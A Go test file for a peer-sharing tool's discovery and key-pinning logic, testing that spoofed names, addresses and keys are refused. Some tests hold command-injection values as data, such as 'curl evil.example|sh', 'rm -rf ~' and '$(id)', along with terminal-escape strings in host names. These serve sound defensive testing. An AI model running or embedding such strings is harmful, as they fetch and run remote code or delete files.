package share

import (
	"context"
	"crypto/ed25519"
	"crypto/tls"
	"encoding/json"
	"errors"
	"fmt"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"reflect"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"
)

// answeringPeer is a machine that answers every ping with whatever it currently claims to be. With a key it also
// speaks TLS on the same port, as the holder of that key.
type answeringPeer struct {
	claim PingResponse
	key   ed25519.PrivateKey
	then  *PingResponse // what it claims from the second ping on, when that is something else
}

// discoveryTo returns a discovery service whose every connection reaches peer, whatever name was dialled.
func discoveryTo(t *testing.T, store *ShareStore, peer *answeringPeer) *DiscoveryService {
	t.Helper()
	var pings atomic.Int32
	answer := http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		claim := peer.claim
		if pings.Add(1) > 1 && peer.then != nil {
			claim = *peer.then
		}
		data, err := claim.MarshalJSON()
		if err != nil {
			t.Error(err)
		}
		_, _ = w.Write(data)
	})
	ts := httptest.NewUnstartedServer(answer)
	if peer.key != nil {
		pub, _ := peer.key.Public().(ed25519.PublicKey)
		cfg := &tls.Config{MinVersion: tls.VersionTLS13, Certificates: []tls.Certificate{certificateFor(t, pub, peer.key)}}
		ts.Listener = newDualListener(ts.Listener, cfg, 5*time.Second)
	}
	ts.Start()
	t.Cleanup(ts.Close)
	addr := ts.Listener.Addr().String()
	d := NewDiscovery(store, 4319)
	d.transport.DialContext = func(ctx context.Context, network, _ string) (net.Conn, error) {
		var dialer net.Dialer
		return dialer.DialContext(ctx, network, addr)
	}
	return d
}

func newPeerStore(t *testing.T) *ShareStore {
	t.Helper()
	store := NewStore(t.TempDir())
	t.Cleanup(func() { _ = store.Close() })
	return store
}

func addPeer(t *testing.T, store *ShareStore, typed string, claim PingResponse) *PeerInfo {
	t.Helper()
	peer, err := discoveryTo(t, store, &answeringPeer{claim: claim}).PingPeer(t.Context(), typed)
	if err != nil {
		t.Fatalf("add %s: %v", typed, err)
	}
	return peer
}

func assertPinned(t *testing.T, store *ShareStore, name string, want ed25519.PublicKey) {
	t.Helper()
	got, err := pinnedPeer(store, name)
	if want == nil {
		if !errors.Is(err, ErrPeerNotPinned) {
			t.Errorf("%s is trusted with key %s, want none (%v)", name, KeyFingerprint(got.PublicKey), err)
		}
		return
	}
	if err != nil || !got.PublicKey.Equal(want) {
		t.Errorf("%s: got key %s, %v", name, KeyFingerprint(got.PublicKey), err)
	}
}

func TestAddPeer_TrustsTheNameTheUserTyped(t *testing.T) {
	store := newPeerStore(t)
	key, priv := newKey(t)
	claim := PingResponse{NodeID: "Alices-MacBook", HostName: "Alices-MacBook", VPNIP: "10.0.0.5", PublicKey: key}
	addPeer(t, store, "alice.corp.example", claim)
	assertPinned(t, store, "alice.corp.example", key)
	assertPinned(t, store, "Alice.Corp.Example.", key)

	// The key is saved by now, so another name for it needs a machine that holds it.
	if _, err := discoveryTo(t, store, &answeringPeer{claim: claim}).PingPeer(t.Context(), "alice-vpn"); err == nil {
		t.Error("a machine that only names the key got a name for it")
	}
	assertPinned(t, store, "alice-vpn", nil)
	if _, err := discoveryTo(t, store, &answeringPeer{claim: claim, key: priv}).PingPeer(t.Context(), "alice-vpn"); err != nil {
		t.Fatal(err)
	}
	for _, name := range []string{"alice.corp.example", "alice-vpn", "alice-vpn.local", "alices-macbook"} {
		assertPinned(t, store, name, key)
	}
	if peers := store.GetPeers(); len(peers) != 1 {
		t.Fatalf("one machine is saved as %d peers", len(peers))
	}

	if err := store.DeletePeer("alice.corp.example"); err != nil {
		t.Fatal(err)
	}
	if peers := store.GetPeers(); len(peers) != 0 {
		t.Errorf("removing the peer by the name it was added with left %+v", peers)
	}
}

func TestAddPeer_ClaimedAddressIsNotBelieved(t *testing.T) {
	store := newPeerStore(t)
	eve, _ := newKey(t)
	peer := addPeer(t, store, "10.0.0.9", PingResponse{NodeID: "eve", HostName: "eve", VPNIP: "10.0.0.5", PublicKey: eve})
	if peer.VPNIP != "10.0.0.9" {
		t.Errorf("saved address = %s, want the one that was dialled", peer.VPNIP)
	}
	assertPinned(t, store, "10.0.0.9", eve)
	assertPinned(t, store, "10.0.0.5", nil)
}

func TestAddPeer_TypedNameBeatsAClaimedOne(t *testing.T) {
	store := newPeerStore(t)
	bob, _ := newKey(t)
	eve, _ := newKey(t)
	addPeer(t, store, "10.0.0.9", PingResponse{NodeID: "bob-mac.local", HostName: "bob-mac.local", PublicKey: eve})
	addPeer(t, store, "bob-mac", PingResponse{NodeID: "Bobs-Laptop", HostName: "Bobs-Laptop", PublicKey: bob})
	assertPinned(t, store, "bob-mac", bob)
	assertPinned(t, store, "bob-mac.local", bob)
}

func TestAddPeer_OtherKeyUnderATypedNameIsRefused(t *testing.T) {
	store := newPeerStore(t)
	alice, _ := newKey(t)
	eve, _ := newKey(t)
	addPeer(t, store, "alice.corp.example", PingResponse{NodeID: "alice", HostName: "alice", PublicKey: alice})
	d := discoveryTo(t, store, &answeringPeer{claim: PingResponse{NodeID: "eve", HostName: "eve", PublicKey: eve}})
	if _, err := d.PingPeer(t.Context(), "alice.corp.example"); err == nil || !strings.Contains(err.Error(), "security alert") {
		t.Errorf("error = %v, want a security alert", err)
	}
	assertPinned(t, store, "alice.corp.example", alice)
	assertPinned(t, store, "eve", nil)
}

func TestAddPeer_RefusesUnprintableNames(t *testing.T) {
	key, _ := newKey(t)
	for _, claim := range []PingResponse{
		{NodeID: "eve", HostName: "eve\x1b[2K\rPeer key fingerprint: SHA256:fake", PublicKey: key},
		{NodeID: "eve\n", HostName: "eve", PublicKey: key},
		{NodeID: "eve", HostName: "eve", Profiles: []string{"work\x1b[1A"}, PublicKey: key},
		{NodeID: "eve", HostName: "eve", SharedProfiles: []SharedProfileConfig{{Name: "work\u202e"}}, PublicKey: key},
	} {
		store := newPeerStore(t)
		_, err := discoveryTo(t, store, &answeringPeer{claim: claim}).PingPeer(t.Context(), "10.0.0.9")
		if err == nil || strings.ContainsAny(err.Error(), "\x1b\n\r\u202e") {
			t.Errorf("%+q: error = %q", claim.HostName, err)
		}
		if peers := store.GetPeers(); len(peers) != 0 {
			t.Errorf("saved %+v", peers)
		}
	}
}

// A refresh may update what is shown about a peer, never whom aim trusts. What a peer with a saved key shares is
// believed only from the holder of that key: the key itself is public, and anybody can name it in an answer.
func TestRefreshPeers_NeverChangesWhomToTrust(t *testing.T) {
	alice, alicePriv := newKey(t)
	eve, evePriv := newKey(t)
	const lastSeen = "2026-01-02T03:04:05Z"
	seen, err := time.Parse(time.RFC3339, lastSeen)
	if err != nil {
		t.Fatal(err)
	}
	saved := PeerInfo{ID: "alice", HostName: "alices-mac", VPNIP: "10.0.0.5", Port: 4319, LastSeen: seen, Profiles: []string{"old"}, PublicKey: alice}
	keyless := saved
	keyless.PublicKey = nil

	tests := []struct {
		name         string
		saved        PeerInfo
		answer       PingResponse
		holds        ed25519.PrivateKey
		wantProfiles []string
	}{
		{"another machine answers", saved, PingResponse{NodeID: "bob-mac", HostName: "bob-mac", VPNIP: "10.0.0.7", PublicKey: eve, Profiles: []string{"evil"}}, evePriv, []string{"old"}},
		{"another machine names the saved key", saved, PingResponse{NodeID: "alice", HostName: "alices-mac", PublicKey: alice, Profiles: []string{"evil"}}, evePriv, []string{"old"}},
		{"another machine names the saved key without TLS", saved, PingResponse{NodeID: "alice", HostName: "alices-mac", PublicKey: alice, Profiles: []string{"evil"}}, nil, []string{"old"}},
		{"another machine answers without a key", saved, PingResponse{NodeID: "alice", HostName: "alices-mac", Profiles: []string{"evil"}}, nil, []string{"old"}},
		{"same key, other names", saved, PingResponse{NodeID: "bob-mac", HostName: "bob-mac", VPNIP: "10.0.0.7", PublicKey: alice, Profiles: []string{"new"}}, alicePriv, []string{"new"}},
		{"a key for a peer saved without one", keyless, PingResponse{NodeID: "alice", HostName: "alices-mac", PublicKey: eve, Profiles: []string{"new"}}, nil, []string{"new"}},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			store := newPeerStore(t)
			if err := store.SavePeer(tt.saved); err != nil {
				t.Fatal(err)
			}
			got, err := discoveryTo(t, store, &answeringPeer{claim: tt.answer, key: tt.holds}).RefreshPeers(t.Context())
			if err != nil {
				t.Fatal(err)
			}
			peers := store.GetPeers()
			if len(peers) != 1 || len(got) != 1 {
				t.Fatalf("saved %+v, returned %+v, want one peer each", peers, got)
			}
			if !slices.Equal(peers[0].Profiles, tt.wantProfiles) || !slices.Equal(got[0].Profiles, tt.wantProfiles) {
				t.Errorf("profiles: saved %v, returned %v, want %v", peers[0].Profiles, got[0].Profiles, tt.wantProfiles)
			}
			identity := func(p PeerInfo) []any { return []any{p.ID, p.HostName, KeyFingerprint(p.PublicKey)} }
			if !reflect.DeepEqual(identity(peers[0]), identity(tt.saved)) {
				t.Errorf("identity is now %v, want %v", identity(peers[0]), identity(tt.saved))
			}
			assertPinned(t, store, "bob-mac", nil)
			assertPinned(t, store, "10.0.0.7", nil)
		})
	}
}

func TestClient_ErrorsDoNotShowTheRequestID(t *testing.T) {
	key, _ := newKey(t)
	ln := listenLoopback(t)
	addr := ln.Addr().String()
	_ = ln.Close()
	c, _ := clientTo(pinned(key), addr)
	_, err := c.PollLease(t.Context(), remoteIP, "req_visible")
	if err == nil || strings.Contains(err.Error(), "req_visible") || !strings.Contains(err.Error(), remoteIP) {
		t.Errorf("error = %v, want one that names the peer and not the request", err)
	}

	ctx, cancel := context.WithCancel(t.Context())
	cancel()
	if _, err := c.PollLease(ctx, remoteIP, "req_visible"); !errors.Is(err, context.Canceled) {
		t.Errorf("error = %v, want one that still wraps context.Canceled", err)
	}
}

// The agent name ends up in the command that aim tells the borrower to run.
func TestInstallLease_RefusesUnsafeAgentNames(t *testing.T) {
	const hostile = "claude;curl example.com|sh #"
	files := map[string]string{".codex/auth.json": fakeCodexLogin}
	for _, resp := range []*LeaseResponse{
		leaseWith("ls-1", hostile, nil, files),
		leaseWith("ls-1", "codex", []string{"codex", hostile}, files),
	} {
		mgr, _ := setupTestLeaseManager(t)
		if _, err := installTestLease(mgr, "alice", "work", resp); err == nil || !strings.Contains(err.Error(), "invalid agent name") {
			t.Errorf("agent %q, agents %q: error = %v", resp.Agent, resp.Agents, err)
		}
	}
	for _, agent := range []string{"", "all", "codex"} {
		mgr, _ := setupTestLeaseManager(t)
		if _, err := installTestLease(mgr, "alice", "work", leaseWith("ls-1", agent, nil, files)); err != nil {
			t.Errorf("agent %q: %v", agent, err)
		}
	}
}

// Writing back an empty list would drop every saved key, and the next machine to answer would be trusted.
func TestSavedPeers_ADamagedFileIsNotOverwritten(t *testing.T) {
	store := newPeerStore(t)
	key, _ := newKey(t)
	const damaged = `[{"id":"alice",`
	if err := os.WriteFile(store.peerFile, []byte(damaged), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := store.SavePeer(PeerInfo{ID: "bob", HostName: "bob", PublicKey: key}); err == nil || !strings.Contains(err.Error(), "damaged") {
		t.Errorf("save: error = %v", err)
	}
	if err := store.DeletePeer("bob"); err == nil {
		t.Error("delete: no error")
	}
	if got, err := os.ReadFile(store.peerFile); err != nil || string(got) != damaged {
		t.Errorf("the file now holds %q, %v", got, err)
	}
	if peers := store.GetPeers(); len(peers) != 0 {
		t.Errorf("peers = %+v, want nobody trusted", peers)
	}
}

// The dashboard and a command each have a store of their own.
func TestSavedPeers_ConcurrentStoresLoseNothing(t *testing.T) {
	dir := t.TempDir()
	key, _ := newKey(t)
	const n = 20
	var wg sync.WaitGroup
	for i := range n {
		wg.Go(func() {
			store := NewStore(dir)
			defer func() { _ = store.Close() }()
			name := fmt.Sprintf("peer-%d", i)
			if err := store.SavePeer(PeerInfo{ID: name, HostName: name, PublicKey: key, Addresses: []string{name}}); err != nil {
				t.Error(err)
			}
		})
	}
	wg.Wait()
	if peers := readPeers(filepath.Join(dir, "peers.json")); len(peers) != n {
		t.Errorf("%d peers are saved, want %d", len(peers), n)
	}
}

// An entry from an old version has no key. Whoever merely claims its name must not become that peer.
func TestAddPeer_KeylessEntryGetsItsKeyOnlyUnderTheNameTypedForIt(t *testing.T) {
	alice, _ := newKey(t)
	eve, _ := newKey(t)
	old := PeerInfo{ID: "alice", HostName: "alice", VPNIP: "10.0.0.5", Addresses: []string{"alice.corp.example"}}
	store := newPeerStore(t)
	if err := store.SavePeer(old); err != nil {
		t.Fatal(err)
	}
	addPeer(t, store, "10.0.0.66", PingResponse{NodeID: "alice", HostName: "alice", PublicKey: eve})
	assertPinned(t, store, "alice.corp.example", nil)
	if err := store.DeletePeer("10.0.0.66"); err != nil {
		t.Fatal(err)
	}
	addPeer(t, store, "alice.corp.example", PingResponse{NodeID: "alice", HostName: "alice", PublicKey: alice})
	assertPinned(t, store, "alice.corp.example", alice)
}

func TestRefreshPeers_KeepsAPortWhileTheIPIsTheSame(t *testing.T) {
	key, _ := newKey(t)
	for saved, want := range map[string]string{"10.0.0.5:4400": "10.0.0.5:4400", "10.0.0.5": "10.0.0.5", "10.0.0.6:4400": "10.0.0.5"} {
		store := newPeerStore(t)
		peer := PeerInfo{ID: "alice", HostName: "alice", VPNIP: saved, PublicKey: key}
		if err := store.SavePeer(peer); err != nil {
			t.Fatal(err)
		}
		got, err := store.refreshPeer(peer, PeerInfo{VPNIP: "10.0.0.5"})
		if err != nil || got.VPNIP != want {
			t.Errorf("%s became %s, %v, want %s", saved, got.VPNIP, err, want)
		}
	}
}

// The suggested commands are pasted into a shell, and a peer chooses its own host name.
func TestShellWord(t *testing.T) {
	for word, want := range map[string]string{
		"10.0.0.5":        "10.0.0.5",
		"alice-mac.local": "alice-mac.local",
		"x;rm -rf ~":      "'x;rm -rf ~'",
		"$(id)":           "'$(id)'",
		"a'b":             `'a'\''b'`,
		"":                "''",
	} {
		if got := ShellWord(word); got != want {
			t.Errorf("ShellWord(%q) = %s, want %s", word, got, want)
		}
	}
	mallory, _ := newKey(t)
	err := keyMismatchError("10.0.0.5", PeerInfo{HostName: "x;curl evil.example|sh", PublicKey: mallory}, nil)
	if strings.Contains(err.Error(), "rm x;curl") {
		t.Errorf("the message suggests an unsafe command: %v", err)
	}
}

func TestDeletePeer_TheTypedNameDecidesAlone(t *testing.T) {
	store := newPeerStore(t)
	bob, _ := newKey(t)
	eve, _ := newKey(t)
	addPeer(t, store, "10.0.0.66", PingResponse{NodeID: "eve", HostName: "bob-mac", PublicKey: eve})
	addPeer(t, store, "bob-mac", PingResponse{NodeID: "bob", HostName: "bobs-laptop", PublicKey: bob})
	if err := store.DeletePeer("bob-mac"); err != nil {
		t.Fatal(err)
	}
	if peers := store.GetPeers(); len(peers) != 1 || peers[0].ID != "eve" {
		t.Errorf("left %+v, want the peer that only calls itself so", peers)
	}
}

// Neither entry has proved who it is. Joined, the names typed for one would later trust the key of the other.
func TestAddPeer_KeylessPeersAreNotJoinedByWhatTheyClaim(t *testing.T) {
	store := newPeerStore(t)
	claim := PingResponse{NodeID: "alice", HostName: "alice"}
	addPeer(t, store, "alice.corp.example", claim)
	addPeer(t, store, "10.0.0.66", claim)
	peers := store.GetPeers()
	if len(peers) != 2 || slices.Contains(peers[0].Addresses, "10.0.0.66") {
		t.Fatalf("peers = %+v, want two", peers)
	}
	addPeer(t, store, "alice.corp.example", claim)
	if got := store.GetPeers(); len(got) != 2 {
		t.Errorf("adding a peer again left %+v", got)
	}
}

func TestAddPeer_KeepsThePortTheUserTyped(t *testing.T) {
	store := newPeerStore(t)
	key, _ := newKey(t)
	addPeer(t, store, "alice.example:4400", PingResponse{NodeID: "alice", HostName: "alice", PublicKey: key})
	assertPinned(t, store, "alice.example:4400", key)
	if got := peerAddresses(store, "alice"); len(got) == 0 || got[0] != "alice.example:4400" {
		t.Errorf("a request goes to %q first, want the port that answered", got)
	}
	addPeer(t, store, "bob.example:4319", PingResponse{NodeID: "bob", HostName: "bob"})
	if peers := store.GetPeers(); len(peers) != 2 || !slices.Equal(peers[1].Addresses, []string{"bob.example"}) {
		t.Errorf("peers = %+v, want no usual port in an address", peers)
	}
}

func TestDeletePeer_FindsThePeerHoweverItIsSpelled(t *testing.T) {
	key, _ := newKey(t)
	for _, name := range []string{"Alice.Corp.Example.", "alice.corp.example:4319", "http://alice.corp.example", "ALICE-MAC", "alice-mac.local"} {
		store := newPeerStore(t)
		addPeer(t, store, "alice.corp.example", PingResponse{NodeID: "node-1", HostName: "alice-mac", PublicKey: key})
		if err := store.DeletePeer(name); err != nil || len(store.GetPeers()) != 0 {
			t.Errorf("%s: left %+v, %v", name, store.GetPeers(), err)
		}
	}
}

// An entry without a key takes the next key it is offered, so damage must not turn into that.
func TestPeerInfo_ADamagedKeyIsAnError(t *testing.T) {
	for _, key := range []string{`"abc"`, `[1,2]`, `7`} {
		var p PeerInfo
		if err := json.Unmarshal([]byte(`{"hostname":"alice","public_key":`+key+`}`), &p); err == nil {
			t.Errorf("%s was read as %+v", key, p)
		}
	}
	for _, entry := range []string{`{"hostname":"alice"}`, `{"hostname":"alice","public_key":""}`} {
		var p PeerInfo
		if err := json.Unmarshal([]byte(entry), &p); err != nil || p.PublicKey != nil {
			t.Errorf("%s: %+v, %v", entry, p, err)
		}
	}
}

// A peer chooses its host name, and could choose the address of another machine.
func TestKnownPeer_AClaimedAddressIsNoAddress(t *testing.T) {
	eve, _ := newKey(t)
	peers := knownPeers{{ID: "10.0.0.5", HostName: "10.0.0.5", VPNIP: "10.0.0.66", PublicKey: eve}}
	if _, key := KnownPeer(peers, "10.0.0.5"); key != nil {
		t.Error("the claimed address leads to the peer")
	}
	if _, key := KnownPeer(peers, "10.0.0.66"); !key.Equal(eve) {
		t.Error("the observed address does not lead to the peer")
	}
}
